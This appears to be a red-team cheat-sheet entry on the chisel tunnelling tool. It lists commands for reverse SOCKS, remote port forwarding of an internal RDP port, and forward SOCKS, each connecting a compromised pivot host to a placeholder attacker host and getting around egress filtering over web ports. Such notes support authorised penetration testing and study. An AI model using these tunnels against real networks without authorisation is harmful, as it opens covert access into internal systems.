---
title: chisel
description: HTTP tunnel; great when only web ports egress. Reverse SOCKS, remote port forwards, and forward SOCKS.
status: unverified
origin: tunneling/tunneling-pivoting.md §2
related:
  - tunneling-and-pivoting/relays
  - tunneling-and-pivoting/ssh
sources:
  - chisel
---

```bash
# --- Reverse SOCKS (most common): server on attacker, client on pivot ---
attacker$ ./chisel server -p 8000 --reverse
pivot$    ./chisel client ATTACKER_IP:8000 R:socks
# -> SOCKS5 on attacker 127.0.0.1:1080 ; use proxychains.

# --- Remote port forward: expose internal TARGET:3389 on attacker:3389 ---
attacker$ ./chisel server -p 8000 --reverse
pivot$    ./chisel client ATTACKER_IP:8000 R:3389:TARGET_IP:3389

# --- Forward SOCKS: server on pivot, client on attacker ---
pivot$    ./chisel server -p 8000 --socks5
attacker$ ./chisel client PIVOT_IP:8000 1080:socks

# Tips: add  --auth user:pass ; run over 443; windows binary chisel.exe same syntax.
```
